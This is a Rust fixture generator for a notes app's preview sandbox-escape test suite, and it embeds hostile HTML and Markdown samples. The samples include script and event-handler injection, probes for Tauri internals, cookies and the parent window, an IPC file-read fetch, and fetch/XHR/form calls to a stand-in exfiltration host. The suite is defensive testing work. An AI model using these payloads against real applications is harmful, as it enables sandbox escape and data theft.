//! Generate the fixtures for the preview sandbox escape suite (NB-024).
//!
//! The point of generating them rather than hand-writing HTML is fidelity: the
//! documents the browser tests load are produced by the *same* renderer,
//! rewriter, CSP builder, and sandbox-attribute code that the running
//! application uses. A change that weakens any of those shows up as a failing
//! browser test rather than as a fixture that quietly went stale.
//!
//! Run with: `cargo run -p nb-core --example preview_fixtures`

use std::fs;
use std::path::PathBuf;

use nb_core::notes::links::{LinkKind, LinkResolver, Resolution};
use nb_core::render::html_rewrite::{base_href_for, rewrite, HtmlRewriteOptions};
use nb_core::render::markdown::{render, RenderContext};
use nb_core::render::template::{csp_for, preview_document, CspContext, PreviewDocument};
use nb_core::types::TrustLevel;

const ORIGIN: &str = "http://localhost:1427";
/// Stands in for the application window origin in the browser harness.
const APP_ORIGIN: &str = "http://localhost:1426";
const VAULT_ID: &str = "fixture-vault";
/// Fixed so the generated fixtures are byte-stable between runs.
const NONCE: &str = "nbfixturenonce";

struct NoLinks;
impl LinkResolver for NoLinks {
    fn resolve(&self, target: &str, _from_dir: &str, _kind: LinkKind) -> Resolution {
        Resolution::Unresolved {
            target: target.to_string(),
        }
    }
}

struct Case {
    /// File name and test id.
    name: &'static str,
    /// Vault-relative path the note pretends to live at.
    path: &'static str,
    trust: TrustLevel,
    source: &'static str,
    kind: Kind,
}

enum Kind {
    Markdown,
    Html,
}

fn main() {
    let out: PathBuf = std::env::args()
        .nth(1)
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from("apps/desktop/e2e/security/fixtures"));
    fs::create_dir_all(&out).expect("create fixture directory");

    let cases = cases();
    let mut manifest = Vec::new();

    for case in &cases {
        let base_href = base_href_for(ORIGIN, VAULT_ID, case.path);
        let body = match case.kind {
            Kind::Markdown => {
                let rendered = render(
                    case.source,
                    &RenderContext {
                        from_dir: "",
                        resolver: &NoLinks,
                        highlight_code: false,
                    },
                );
                preview_document(&PreviewDocument {
                    title: &rendered.title,
                    body_html: &rendered.html,
                    base_href: &base_href,
                    style_href: None,
                    note_path: case.path,
                    trust: case.trust,
                    body_class: "",
                    nonce: NONCE,
                })
            }
            Kind::Html => {
                rewrite(
                    case.source,
                    &HtmlRewriteOptions {
                        base_href: &base_href,
                        style_href: None,
                        trust: case.trust,
                        note_path: case.path,
                        nonce: NONCE,
                    },
                )
                .0
            }
        };

        let file = format!("{}.html", case.name);
        fs::write(out.join(&file), body).expect("write fixture");
        manifest.push(serde_json::json!({
            "name": case.name,
            "file": file,
            "path": case.path,
            "trust": case.trust,
            "csp": csp_for(case.trust, CspContext { origin: ORIGIN, app_origin: APP_ORIGIN, nonce: NONCE }),
            "sandbox": case.trust.sandbox_attr(),
            "allow": case.trust.allow_attr(false),
        }));
    }

    let manifest = serde_json::json!({
        "origin": ORIGIN,
        "vaultId": VAULT_ID,
        "cases": manifest,
    });
    fs::write(
        out.join("manifest.json"),
        serde_json::to_string_pretty(&manifest).expect("serialise manifest"),
    )
    .expect("write manifest");

    println!("wrote {} fixtures to {}", cases.len(), out.display());
}

fn cases() -> Vec<Case> {
    vec![
        Case {
            name: "static-script",
            path: "hostile/static.html",
            trust: TrustLevel::Static,
            kind: Kind::Html,
            source: r#"<!doctype html>
<html><head><title>Static</title></head>
<body>
<h1 id="heading">Static note</h1>
<script>
  // A beacon to a *same-origin* image URL. `img-src 'self'` permits the
  // request, so the only thing that can stop it is `script-src 'none'`: if the
  // test server sees this hit, script execution was not blocked.
  new Image().src = '/beacon?case=static-script&via=script';
  document.title = 'PWNED';
</script>
<img id="handler" src="data:," onerror="new Image().src='/beacon?case=static-script&via=onerror'" />
<div onclick="new Image().src='/beacon?case=static-script&via=onclick'">click me</div>
<svg><a xlink:href="javascript:void(new Image().src='/beacon?case=static-script&via=svg')"><text>svg</text></a></svg>
</body></html>"#,
        },
        Case {
            name: "scripts-mode",
            path: "hostile/scripts.html",
            trust: TrustLevel::Scripts,
            kind: Kind::Html,
            source: r#"<!doctype html>
<html><head><title>Scripts</title></head>
<body>
<h1 id="heading">Scripts note</h1>
<div id="probe">waiting</div>
<script>
  // Everything a hostile note would try. The results are read by the test.
  window.__nbProbe = {};
  const p = window.__nbProbe;
  try { p.tauriInternals = typeof window.__TAURI_INTERNALS__; } catch (e) { p.tauriInternals = 'threw'; }
  try { p.tauri = typeof window.__TAURI__; } catch (e) { p.tauri = 'threw'; }
  try { p.parentDoc = window.parent.document ? 'reachable' : 'null'; } catch (e) { p.parentDoc = 'threw'; }
  try { p.topLocation = String(window.top.location.href); } catch (e) { p.topLocation = 'threw'; }
  try { p.opened = String(window.open('https://example.com')); } catch (e) { p.opened = 'threw'; }
  try { p.storage = window.localStorage ? 'reachable' : 'null'; } catch (e) { p.storage = 'threw'; }
  try { p.cookie = document.cookie; } catch (e) { p.cookie = 'threw'; }
  p.origin = String(window.origin);
  // The positive control for the Static case: the same beacon, from a mode
  // where scripts *are* allowed. If this one does not arrive, the test is
  // broken rather than the sandbox being strong.
  new Image().src = '/beacon?case=scripts-mode&via=script';
  document.getElementById('probe').textContent = 'ready';
</script>
</body></html>"#,
        },
        Case {
            name: "network",
            path: "hostile/network.html",
            trust: TrustLevel::Scripts,
            kind: Kind::Html,
            source: r#"<!doctype html>
<html><head><title>Network</title></head>
<body>
<div id="probe">waiting</div>
<script>
  window.__nbNet = { fetch: 'pending', image: 'pending', xhr: 'pending', ipc: 'pending' };
  fetch('https://nb-exfiltration.example/steal?d=1')
    .then(() => { window.__nbNet.fetch = 'allowed'; })
    .catch(() => { window.__nbNet.fetch = 'blocked'; });
  fetch('http://ipc.localhost/plugin:fs|read_file')
    .then(() => { window.__nbNet.ipc = 'allowed'; })
    .catch(() => { window.__nbNet.ipc = 'blocked'; });
  const img = new Image();
  img.onerror = () => { window.__nbNet.image = 'blocked'; };
  img.onload = () => { window.__nbNet.image = 'allowed'; };
  img.src = 'https://nb-exfiltration.example/pixel.png';
  try {
    const xhr = new XMLHttpRequest();
    xhr.onerror = () => { window.__nbNet.xhr = 'blocked'; };
    xhr.onload = () => { window.__nbNet.xhr = 'allowed'; };
    xhr.open('GET', 'https://nb-exfiltration.example/xhr');
    xhr.send();
  } catch (e) { window.__nbNet.xhr = 'threw'; }
  document.getElementById('probe').textContent = 'ready';
</script>
</body></html>"#,
        },
        Case {
            name: "navigation",
            path: "hostile/navigation.html",
            trust: TrustLevel::Static,
            kind: Kind::Html,
            source: r#"<!doctype html>
<html><head>
<base href="file:///" />
<meta http-equiv="Content-Security-Policy" content="default-src *; script-src * 'unsafe-inline'" />
<meta http-equiv="refresh" content="0; url=https://nb-exfiltration.example/" />
<title>Navigation</title>
</head>
<body>
<a id="external" href="https://nb-exfiltration.example/landing" target="_blank" download="notes.zip">external</a>
<a id="internal" href="./other.html">internal</a>
<a id="js" href="javascript:document.title='PWNED-JS'">javascript</a>
<form id="form" action="https://nb-exfiltration.example/post" method="post"><button>send</button></form>
<iframe id="nested" src="https://nb-exfiltration.example/frame"></iframe>
<object data="https://nb-exfiltration.example/object"></object>
<embed src="https://nb-exfiltration.example/embed" />
</body></html>"#,
        },
        Case {
            name: "hostile-styles",
            path: "hostile/styles.html",
            trust: TrustLevel::Static,
            kind: Kind::Html,
            source: r#"<!doctype html>
<html><head><title>Hostile styles</title>
<style>
  /* A folder stylesheet trying to reach the application. Everything here
     applies inside the frame's document and nowhere else. */
  :root, html, body { background: #ff0000 !important; }
  #app-secret { display: none !important; opacity: 0 !important; }
  .nb-chrome, [data-testid], header, footer, aside { display: none !important; }
  * { position: fixed !important; inset: 0 !important; z-index: 2147483647 !important; }
</style>
</head>
<body>
<p id="inside">a note that would like to restyle the application</p>
</body></html>"#,
        },
        Case {
            name: "markdown-injection",
            path: "hostile/note.md",
            trust: TrustLevel::Static,
            kind: Kind::Markdown,
            source: r#"# Hostile Markdown

<script>document.title = 'PWNED-MD'; window.__nbPwned = true;</script>

<img src="x" onerror="document.title='PWNED-MD-HANDLER'">

<a href="javascript:document.title='PWNED-MD-JS'">click</a>

<iframe src="https://nb-exfiltration.example/frame"></iframe>

<style>body { display: none }</style>

[external](https://nb-exfiltration.example/link)

<div style="position:fixed;inset:0;background:red;z-index:9999">overlay</div>
"#,
        },
    ]
}
